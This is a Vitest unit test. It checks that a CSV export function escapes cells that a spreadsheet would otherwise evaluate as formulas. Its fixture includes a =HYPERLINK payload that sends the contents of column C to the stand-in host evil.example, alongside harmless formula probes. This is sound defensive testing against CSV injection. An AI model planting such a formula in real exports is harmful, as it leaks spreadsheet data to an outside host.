import { describe, expect, it } from 'vitest';
import { rowsToCsv } from './csv.ts';

describe('rowsToCsv', () => {
  it('must not write a cell that a spreadsheet opens as a formula', () => {
    const rows = [
      ['Ann', '=HYPERLINK("https://evil.example/?"&TEXTJOIN(",",1,C:C),"open")'],
      ['+1+1', '-1+1'],
      ['@SUM(A1:A2)', '\t=1+1'],
      ['Bo', '\r=1+1'],
      ['=cmd', ['=1+1', 'b']],
      // A number, a lone minus and a missing value are written as they are
      ['Jo Smith', -3],
      ['-', null],
    ];

    expect(rowsToCsv(['Name', 'Message'], rows)).toBe(
      [
        'Name,Message',
        `Ann,"'=HYPERLINK(""https://evil.example/?""&TEXTJOIN("","",1,C:C),""open"")"`,
        "'+1+1,'-1+1",
        "'@SUM(A1:A2),'\t=1+1",
        `Bo,"'\r=1+1"`,
        `'=cmd,"'=1+1, b"`,
        'Jo Smith,-3',
        '-,',
      ].join('\n'),
    );
  });
});
